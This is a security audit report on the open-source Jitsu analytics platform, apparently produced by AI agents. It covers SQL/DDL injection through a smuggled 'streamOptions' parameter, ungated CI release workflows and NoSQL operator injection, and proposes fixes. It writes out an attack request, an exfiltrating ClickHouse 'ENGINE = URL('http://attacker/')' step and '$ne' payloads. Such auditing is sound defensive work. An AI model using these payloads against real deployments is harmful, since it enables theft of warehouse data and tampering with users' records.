# Jitsu audit — proof for the CRITICAL findings

**Target:** jitsucom/jitsu @ `a25b48f` (clone at `/private/var/folders/5l/_86lydwj7wg5dm68rnw17tjm0000gn/T/opencode/jitsu-audit/jitsu`)
**Audit:** 8 parallel agents (wave 1) + 6 Shannon-style exploit-or-drop verification agents (wave 2)
**Date:** 2026-12-19

## Evidence legend

| Tag | Meaning |
|-----|---------|
| **VERIFIED** | Re-checked by the main agent directly in the source at the cited lines |
| **TRACED** | Followed end-to-end by an audit agent, with file:line evidence in its report |
| **NOT EXECUTED** | No live Jitsu deployment was available; nothing was fired at a running instance |

---

## Summary

| ID | Severity | Finding | Reachable by | Status |
|----|----------|---------|--------------|--------|
| CRIT-01 | CRITICAL | Event-controlled `streamOptions` → `columnTypes` → SQL/DDL injection in every SQL warehouse loader | Public write key + a SQL destination | VERIFIED mechanism, NOT EXECUTED |
| CRIT-02 | CRITICAL* | Release workflows dispatchable from any branch with no `environment:` gate | Repo write access | VERIFIED triggers, TRACED impact |
| CRIT-03 | CRITICAL* | `builder-image.yml` overwrites `jitsu-builder:latest`, executed with OIDC + write token | Repo write access | VERIFIED pieces, TRACED exploit |

\* CRIT-02/03 require a collaborator with write access (insider or compromised account), not an anonymous attacker.

Near-critical (conditional, not counted as critical):

| ID | Why not confirmed |
|----|-------------------|
| ClickHouse "SELECT-only" gateway bypass (`sql/query.ts:81-90,135-160`) | Would be CRITICAL (cross-tenant warehouse access) if `node-sql-parser` round-trips `file()`/`url()`/`INTO OUTFILE`; the parser could not be executed here |
| Admin forgery via `oidc-session` + shipped `JWT_SECRET` + `sha256(email)` admin id | Needs a deployment that keeps the public dev defaults |

---

## CRIT-01 · `streamOptions` → `columnTypes` SQL/DDL injection

**Severity:** CRITICAL · **Precondition:** a SQL destination with `dataLayout: "segment"` and an attacker-held write key · **NOT EXECUTED**

### Attack shape

```json
POST /api/s/<write-key>
{ "type": "track", "event": "x&streamOptions={\"columnTypes\":{\"evil\":\"String\"}}", ... }
```

The event name becomes the table name, which is concatenated unencoded into the internal bulker URL. The embedded `&streamOptions=...` becomes a second query parameter, bulker stores it as a Kafka header, and re-applies it after the destination's own options. `columnTypes` is a registered option whose text bypasses the `__sql_type` allowlist and lands verbatim in column DDL/DML.

### Verified chain (each link re-checked in source)

| # | Link | Source |
|---|------|--------|
| 1 | Table name is event-controlled: `table: event.event` for track events in the multi-table segment layout | `libs/destination-functions/src/functions/bulker-destination.ts:189` (layout selected at `:261`) |
| 2 | Interpolated unencoded: `` `${bulkerEndpoint}/post/${destinationId}?tableName=${table}${bulkerPartitionParam(...)}` `` | `bulker-destination.ts:319` |
| 3 | Bulker accepts `streamOptions` from the query string: `utils.NvlString(c.GetHeader("streamOptions"), c.Query("streamOptions"))` | `bulker/bulkerapp/app/router.go:141` |
| 4 | It is persisted as a Kafka header | `router.go:195-196` |
| 5 | Header options are appended **after** the destination's options | `bulker/bulkerapp/app/batch_consumer.go:182-190`, applied at `:193` |
| 6 | Later options win: each option is a closure that writes into `StreamOptions` | `bulker/bulkerlib/options.go:260-267` |
| 7 | `columnTypes` is parsed with no validation of the SQL type text: `sqlTypes.With(key, t)` / `WithDDL(key, t[0], t[1])` | `bulker/bulkerlib/implementations/sql/options.go:12-38` |
| 8 | It becomes the DDL type: `ColumnTypesOption.Get(&ps.options)` merged into `sqlTypesHints` | `sql/abstract.go:99`, `:151-158` |
| 9 | Formatted raw into the statement: `fmt.Sprintf("%s %s", quotedName, columnSQLType)` | `chColumnDDL` `clickhouse.go:1057-1071`; `pgColumnDDL` `postgres.go:473-483` |

### Impact if executed

- **ClickHouse:** replace the table engine, e.g. `ENGINE = URL('http://attacker/')` → every subsequently inserted event is shipped to the attacker.
- **Postgres:** `createTableOnly` runs `ExecContext` with no arguments; pgx falls back to the simple protocol, so multi-statement SQL executes with the warehouse credentials.

### What is NOT proven

- No running ClickHouse/Postgres with a configured SQL destination was available: no live exploit was fired.
- Severity assumes the warehouse user can alter a table engine or run stacked statements. Plausible for a loader that owns its tables; not demonstrated.
- Assessed exploitability confidence: **8/10**.

### Suggested fix

Validate that `table` matches `^[A-Za-z0-9_-]+$` before building the URL (and URL-encode it), reject `streamOptions` from the query string in `router.go`, and allowlist SQL type names in `ColumnTypesOption`.

---

## CRIT-02 · Release workflows dispatchable from any branch, no environment gate

**Severity:** CRITICAL* (write access required) · **VERIFIED triggers + gate absence, TRACED impact**

### Verified directly

- `workflow_dispatch:` exists in `publish.yml:23`, `services.yaml:42`, `cli.yaml:28`, `client-libraries.yaml:22`.
- `grep -rn "environment:" .github/workflows/` → **no matches**: no deployment protection anywhere.
- `services.yaml:481` grants `id-token: write`; `:493` mints the npm OIDC token; `:518-519` pass `ACTIONS_ID_TOKEN_REQUEST_URL/TOKEN` into the builder container.

### Traced exploit

A write-access user dispatches a release workflow from an unmerged branch: production `:latest`/`:stable` images and npm `latest` packages are published from unreviewed code, and release tags can be created. No environment gate, no branch restriction, no approval step stands in the way.

### What is NOT proven

- The exact per-job permission matrix and every publish step were traced by an agent, not re-executed by the main agent.
- Requires repo write access.

### Suggested fix

Add `environment: production` (with required reviewers) to release jobs, restrict dispatch to the default branch (`if: github.ref == 'refs/heads/newjitsu'`), and set `permissions: {}` at workflow level.

---

## CRIT-03 · Mutable `jitsu-builder:latest` executed with OIDC + write tokens

**Severity:** CRITICAL* (write access required) · **VERIFIED pieces, TRACED exploit**

### Verified directly

- `builder-image.yml` publishes `jitsu-builder:latest` and has `workflow_dispatch:` (`:31`), so it can be run from any ref a write-access user can push.
- `services.yaml:518-519` passes the OIDC request URL/token into the container.
- Consumers pull `jitsucom/jitsu-builder:latest` (`lint.yml:72`, `services.yaml:514`, `cli.yaml:117`, `client-libraries.yaml:111`, `all.Dockerfile:41`).

### Traced exploit

Overwrite `latest` with a branch-controlled build → the next release job executes it with OIDC + write token → mint npm provenance tokens, read the persisted checkout token, tamper with all builds and the production images built from the same stage.

### Suggested fix

Consume the builder image by digest; never pass OIDC request tokens into a container whose image is not digest-pinned.

---

## Highs with the strongest proof

| ID | Finding | Verdict | Evidence |
|----|---------|---------|----------|
| H-04 | NoSQL operator injection via `event.userId` (profiles) | **PROVEN** | No type validation from HTTP body to Mongo filter (Go generic JSON map → `JSON.parse` cast → driver v7 operator passthrough); needs a two-language payload `{"$ne":[null,null]}` because the update is an aggregation pipeline |
| H-05 | NoSQL operator injection via `event.anonymousId` (user-recognition) | **PROVEN** | Exact `{"$ne": null}` payload reads, deletes and re-labels all anonymous events; console export always prepends user-recognition |
| H-06 | Firebase token without `internalId` → Prisma drops `userId` filter | **PROVEN** (Firebase enabled) | `create-session` mints a cookie for any verified token; `nextJsApiHandler` checks truthiness only; `SessionUser` zod schema never parsed; executed PoC `poc/prisma-undefined-filter.mjs` |
| H-07 | `oidc-session` accepts any JWT signed with the shared NextAuth secret | **PROVEN** (dynamic OIDC enabled) | Public `state` JWT replayed as session, renewable 7 days; executed PoC `poc/oidc-session-confusion.mjs` |

H-06/H-07 impact bound: cross-tenant metadata disclosure + mass preference corruption. No chain to workspace data, key minting or privilege escalation was found: those paths hit a required `userId` write or a `requireDefined` guard.

---

## Method and limits

- Wave 1: 8 read-only agents over the clone (secrets, CI/CD, injection, console authz, frontend, webhooks, supply chain, contributions), producing 123 security findings and 48 contribution items.
- Wave 2: 6 Shannon-style agents (source-informed attack paths, exploit-or-drop) verifying the 8 highs and hunting for criticals. A finding is only counted when a code path supports it.
- **No live application was running.** "PROVEN" means a fully traced, precondition-checked code path (plus a runnable logic PoC where noted), never a live exploit.
- The repo clone was not modified.

## Evidence index

- `HIGHS.md` — the 8 highs with verdicts
- `findings/01-…08-*.md` — wave-1 reports
- `findings/high-01-console.md`, `high-02-nosql.md`, `high-03-cicd.md` — high verifications
- `findings/hunt-01-console.md`, `hunt-02-rotor.md`, `hunt-03-bulker.md` — critical hunts
- `poc/oidc-session-confusion.mjs`, `poc/prisma-undefined-filter.mjs` — executed PoCs
- `/Users/vikas/dev/project/pra/jitsu-audit-report.html` — full HTML report
